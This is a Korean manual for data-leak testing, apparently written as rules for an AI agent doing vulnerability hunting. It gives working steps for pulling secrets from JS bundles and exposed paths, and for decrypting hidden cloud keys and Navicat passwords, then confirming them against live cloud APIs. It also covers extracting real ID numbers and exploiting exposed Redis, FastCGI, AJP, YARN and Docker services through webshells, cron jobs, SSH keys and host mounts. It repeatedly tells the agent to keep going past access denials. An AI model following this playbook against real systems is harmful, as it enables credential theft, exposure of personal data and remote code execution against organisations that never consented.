> 보고 여부는 `~/.grok/rules/vuln-report-format.md`만 따른다. 본 문서는 버전/프레임워크/health/계정 없는 껍데기/지문 → 완전한 계정 정보, 키, 타 주체 비즈니스 데이터까지 계속 파는 테스트를 다룬다. 계정 정보/클라우드 키/토큰을 확보했다면 반드시 가짜 값과 대조하고, 키 확인 요청으로 신원이나 목록을 끌어낸 뒤 운영에 영향 없는 읽기 전용 사례까지 확인해서 제출한다. 휴대폰 번호 암복호화 키는 적지 않는다.
> 구조: 본 문서는 비교적 짧으므로 전체를 열어 볼 수 있다. 미들웨어 포트는 보이면 공격하고(§5), 모든 사이트마다 포트를 먼저 스캔하지 않는다.

# 정보 유출 테스트 매뉴얼

## 1. 주요 유출 지점

### 1.1 API 응답 필드 과다 노출

```bash
# 로그인/사용자 정보 API가 민감 필드를 반환하는지 테스트
curl "https://target.com/api/user/info" \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool

# 주목할 필드:
# password, passwordHash, salt
# idCard, bankCard, realName
# phone (마스킹 안 됨), email
# secretKey, apiKey, token
# internal fields: is_admin, role, balance_internal
```

### 1.2 에러 메시지 유출

```bash
# 기형 요청을 보내 에러 유발
curl "https://target.com/api/user?id='"
curl "https://target.com/api/user?id[]=1"

# 응답에서 확인할 항목:
# 데이터베이스 에러(SQL 구문 노출)
# Stack trace(코드 경로 노출)
# 내부망 IP 주소
# 프레임워크/버전 정보
```

---

## 2. 파일/디렉터리 유출

### 2.1 주요 민감 경로

```bash
# 개발 잔여 파일
/.git/config
/.git/HEAD
/.svn/entries
/.DS_Store
/.env
/.env.local
/.env.production
/config.php
/config.yml
/application.properties
/application.yml
/web.config

# 백업 파일
/index.php.bak
/index.php~
/backup.zip
/backup.tar.gz
/www.zip
/site.tar.gz
/db.sql
/database.sql

# API 문서(엔드포인트 목록 유출 가능)
/swagger-ui.html
/api-docs
/v2/api-docs
/swagger.json
/openapi.json
/doc.html
/redoc

# 모니터링/운영 엔드포인트
/actuator
/actuator/env
/actuator/mappings
/actuator/beans
/metrics
/health
/info
```

### 2.2 자동 스캔

```bash
# ffuf 일괄 점검
ffuf -u "https://target.com/FUZZ" \
  -w sensitive_paths.txt \
  -mc 200,301,302,403 \
  -t 30 -o leaks.json -of json

# ffuf 결과에서 403 필터링(내용이 있지만 차단되었을 수 있어 심층 확인 가치 있음)
cat leaks.json | python3 -c "
import json, sys
data = json.load(sys.stdin)
for r in data['results']:
    print(f\"{r['status']} {r['url']} ({r['length']} bytes)\")
"
```

---

## 3. JS 파일 정보 유출

```bash
# JS 파일에서 민감 정보 추출
# 모든 JS를 내려받은 뒤 검색:
grep -rE "(apiKey|api_key|secret|password|token|ak|sk)\s*[=:]\s*['\"][^'\"]{8,}" *.js

# AK/SK 유출(클라우드 서비스 자격 증명)
grep -E "AKID[A-Za-z0-9]{16,}" *.js       # 클라우드 벤더 AK 접두사
grep -E "LTAI[A-Za-z0-9]{16,}" *.js       # 클라우드 벤더 AK 접두사
grep -E "AKIA[A-Za-z0-9]{16,}" *.js       # AWS
grep -E "[a-zA-Z0-9+/]{40}=" *.js         # Base64 키 의심

# GitHub PAT(문서/커뮤니티 사이트는 기여자 플러그인용 키를 번들에 넣는 경우가 많음)
grep -oE "ghp_[A-Za-z0-9]{20,}" *.js
grep -oE "github_pat_[A-Za-z0-9_]{20,}" *.js

```

### 3.1 문서 사이트 GitHub PAT

오픈소스 문서/커뮤니티 프런트엔드는 GitHub org, 기여자, star 수를 불러오기 위해 `ghp_` / `github_pat_`를 번들 JS에 넣는 경우가 많다.

로그인하지 않고 JS에서 꺼내 확인한다.

```bash
curl -s "https://api.github.com/user" -H "Authorization: token $PAT"
# 대조군: 헤더가 없으면 401이어야 함
curl -s "https://api.github.com/user/repos?affiliation=owner&per_page=5" -H "Authorization: token $PAT"
```

성공 기준: me가 실제 사용자 login/이름이고, 해당 계정 저장소에서 `permissions.admin=true`다(이 GitHub 계정처럼 사용할 수 있음). 공식 org 저장소가 pull뿐이어도 개인 저장소 admin 권한을 피해 내용에 적는다.

오탐: 키가 폐기됨. `/user`가 401. 공개 org만 읽는 GitHub App 설치 토큰에 불과함. 실제 키 값은 정식 보고서에만 넣고 본 문서에는 넣지 않는다.

### viewer JS XOR로 숨긴 객체 스토리지 영구 키 (단축표 포인터 있음)

식별: 랜딩 페이지/viewer JS에 `usePrivateCode`(또는 유사 함수명)가 있고, `COS_TOKEN`의 SECRET_ID/SECRET_KEY가 평문 AKID가 아니다. 인코딩 방식은 앞 16글자를 순환 XOR 키로 쓰고, 뒤의 hex 구간을 풀면 영구 AK/SK가 나온다. `AKID`만 grep하면 키가 없다고 오판한다.

공격(비로그인): 복호화 후 `클라우드 STS API` **GetCallerIdentity**에 서명하고, 이어서 `클라우드 CAM API` **GetUserAppId**를 호출한다. ListBuckets가 403이어도 멈추지 않는다.

성공 기준: AccountId/Uin/AppId가 조회된다. 몇 분 만에 만료되는 임시 표가 아니라 장기 키다.

오탐: 복호화해 클라우드 API 호출 시 AuthFailure. `exampleValue`가 `hello_world` 같은 플레이스홀더로 풀림. 실제 키 값은 정식 보고서에만 넣고 본 문서에는 넣지 않는다. 한 사이트에서 실패했다고 단축표의 이 행을 지우지 않는다.

### 관리 콘솔 JS에 하드코딩된 CI 저장소 키 (단축표 포인터 있음)

식별: 관리 콘솔 프런트엔드 JS에 CI의 `pipelineId` + base64 `auth`가 하드코딩되어 있고, 비로그인 trigger 엔드포인트가 있다.

공격(비로그인): auth를 복사해 `Git 호스팅 오픈 API` open-api `DescribeMyDepots`를 호출한다. 해당 사이트 trigger는 대조군으로만 쓴다.

성공 기준: 다른 팀의 비공개 저장소 이름/HttpsUrl/ProjectId가 나열되거나, 키 scope에 `depot_read`가 있고 오픈 API가 키를 인정한다.

오탐: 키 만료. 공개 저장소임. trigger가 서비스 종료만 반환하고 비공개 저장소 조회를 증명하지 못함. 실제 키 값은 정식 보고서에만 넣고 본 문서에는 넣지 않는다. 한 사이트에서 실패했다고 단축표의 이 행을 지우지 않는다.

### 문서 chunk 안의 실제 신분증 예시 (단축표 포인터 있음)

식별: 오픈 플랫폼 문서 센터. 페이지 문서/분류 API는 401. 진입 script에 DocPage 동적 `import()`의 `technical-document`(또는 유사 문서 chunk)가 있다. 「디버그 문서에 AppSecret 하드코딩」 항목과 다른 항목이다.

공격(비로그인): 문서 API가 401이어도 멈추지 않는다. 메인 페이지 script → DocPage `import()` → 문서 chunk를 따라가 요청/응답 예시 전문에서 신분증 번호, 휴대폰, 이름을 추출한다. 체크섬을 통과한 경우에만 진행한다.

성공 기준: 체크섬을 통과하는 신분증 번호 + 이름/휴대폰이 서로 대응된다.

오탐: 장삼/110101 같은 플레이스홀더. 체크섬이 맞지 않는 조작 번호. 빈 `appliIdNo` 템플릿. 공개 제품 설명서만 있고 예시 전문이 없음. 한 사이트에서 실패했다고 단축표의 이 행을 지우지 않는다. 실제 신분증 값은 정식 보고서에만 넣는다.

### 익명 서명 발급 패키지 안의 연결 설정 (단축표 포인터 있음)

식별: 기업 소프트웨어 센터를 열면 로그인 페이지가 나오지만, 별도로 쿠키 없이 객체 스토리지 서명 URL을 발급하는 엔드포인트가 있거나 같은 사이트 `/download/`+소프트웨어 파일명을 쿠키 없이 내려받을 수 있다. 압축 파일 안에 Navicat `ncx`(연결 이름, Host, 계정, `SavePassword` 암호문)가 들어 있다. 메인 페이지가 로그인 벽으로 302 리다이렉트할 때 **302 응답 본문에 인라인된 서명 발급 함수도 진입점으로 친다.** 도착한 로그인 페이지만 보지 않는다.

공격(비로그인): 서명 발급 엔드포인트에서 서명된 URL을 받아 Range GET으로 실제 zip을 받는다. **서명 발급이 없거나 로그인이 필요해도 멈추지 않는다.** 302 본문이나 메인 소프트웨어 목록의 파일명으로 같은 사이트 `GET /download/{파일명}`을 직접 내려받는다(임의 파일명은 보통 메인으로 302되고, 맞는 이름만 200). `*.ncx`를 압축 해제한다. Password는 Navicat 12 고정 키 `libcckeylibcckey`, IV `libcciv libcciv`로 AES-128-CBC 복호화하고 PKCS7 패딩을 제거한다.

성공 기준: 내부망 DB Host+계정+평문 비밀번호. 실제 키 값은 정식 보고서에만 넣는다.

오탐: 패키지 안에 공개 클라이언트만 있고 연결 설정이 없음. 암호문이 복호화되지 않음. 한 사이트에서 실패했다고 단축표의 이 행을 지우지 않는다.

### 분산 파일 master 비인가 사용자 키 (단축표 포인터 있음)

식별: 공인 HTTP `/version`이 `"Model":"master"`를 반환한다(분산 파일 클러스터). 관리 엔드포인트가 로그인 없이 열린다.

공격(비로그인):

1. `GET /user/list`로 `access_key`+`secret_key` 확보
2. 대조군: 가짜 16자리 ak로 `GET /user/akInfo?ak=`를 호출하면 `access key not exists`가 나와야 하고, 진짜 ak는 `user_id`/user_type을 반환한다
3. `GET /admin/getVol?name=`으로 다른 사용자의 업무 볼륨(Owner / InodeCount) 확인

성공 기준: 완전한 AK/SK이며 진짜 키로 신원/다른 사용자 업무 볼륨이 조회된다.

오탐: 버전/클러스터 이름만 나오고 키가 없음. list가 비어 있음. 진짜·가짜 키 응답이 동일함. 본인 소유의 빈 테스트 볼륨뿐임. 실제 키 값은 정식 보고서에만 넣고 본 문서에는 넣지 않는다. 한 사이트에서 실패했다고 단축표의 이 행을 지우지 않는다.

```bash
# 내부망 주소 유출
grep -oE "192\.168\.[0-9]{1,3}\.[0-9]{1,3}" *.js
grep -oE "10\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}" *.js
grep -oE "172\.(1[6-9]|2[0-9]|3[01])\.[0-9]{1,3}\.[0-9]{1,3}" *.js
```

---

## 4. 특수 API 유출

### 4.1 페이징 API 범위 초과

```bash
# 큰 페이지 번호로 전체 데이터 획득
?page=99999&pageSize=1000
?offset=0&limit=99999

# 내보내기 API의 수량 제한 누락
/api/export/users?format=csv
/api/export/orders?startTime=2020-01-01&endTime=2026-01-01
```

### 4.2 검색 API 와일드카드

```bash
# 퍼지 검색으로 전체 데이터 획득
?keyword=%         # URL 인코딩된 %, SQL LIKE 와일드카드
?keyword=*
?keyword=.         # 일부 시스템
?q=               # 빈 검색어로 전체 반환
```

### 4.3 GraphQL 인트로스펙션

```bash
# GraphQL API schema 유출
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name } } } }"}'

# 전체 schema가 반환되면 비공개 API와 필드가 유출될 수 있음
```

---

## 5. 미들웨어 포트를 발견했을 때의 공격

> **보일 때만 공격한다.** 모든 사이트마다 먼저 nmap으로 전체 포트를 스캔하지 않는다. shodan/진입/응답 헤더에서 이미 아래 포트나 콘솔이 드러났을 때 표를 따라 진행한다. 뚫리면 `vuln-report-format`에 따라 기록하고, health/버전 껍데기라면 계정 정보까지 계속 추적하며 PONG에서 멈추지 않는다.

| 발견 대상 | 공격 대상 | 성공 기준 | 오탐 / 전환 |
|--------|------|------------|-------------|
| `:6379` Redis, 무비밀번호 `PING`→`PONG` | webshell / crontab / `authorized_keys` 쓰기(디렉터리가 실제 web 루트 또는 cron이어야 함). SSRF로 이 포트에 접근할 때는 `gopher://` 사용(`ssrf-test.md` 참고) | 명령 실행 또는 업무 DB 읽기 | `requirepass` 있음. `CONFIG` rename됨. `PING`만 가능 |
| `:873` rsync 익명 `rsync host::`로 모듈 목록 출력 | 업무 파일 다운로드. 모듈이 쓰기 가능하면 cron 쓰기 가능 여부 확인 | 키/업무 데이터 추출 | 빈 모듈. 읽기 전용이고 공개 정적 파일뿐 |
| `:9000` PHP-FPM/FastCGI 직접 노출 | FastCGI 패킷으로 기존 `.php` 실행(`PHP_VALUE=auto_prepend_file=php://input`). SSRF는 gopherus fastcgi 사용 | 지정 PHP 실행 | Unix socket 전용이거나 외부 9000이 FPM이 아님 |
| `:8009` AJP | Ghostcat으로 `/WEB-INF/web.xml` 읽기(`path-traversal-lfi-test.md` §21 참고) | web.xml / class 읽기 | `secretRequired`. 포트가 AJP가 아님 |
| `:8088` Hadoop YARN UI | `POST /ws/v1/cluster/apps/new-application` 후 `commands`를 담은 app 제출 | 클러스터에서 명령 실행 | UI 로그인 벽만 있음. 제출 시 401 |
| `:2375` Docker API | `GET /v1.24/containers/json`. create 가능하면 `/:/host` 마운트 | 컨테이너 목록 조회 또는 호스트 파일 읽기 | TLS 2376에 클라이언트 인증서 없음. version만 노출 |
| `/h2-console` | JDBC URL JNDI 또는 `CREATE ALIAS`(`jndi-injection-test.md` 「H2 Console」 참고) | 명령 실행 | localhost에서만 열림 |

공인 직접 공격과 SSRF 내부망 공격은 동일한 sink이며 진입점만 다르다. 위 포트가 없으면 이 표 때문에 스캔하지 않는다.
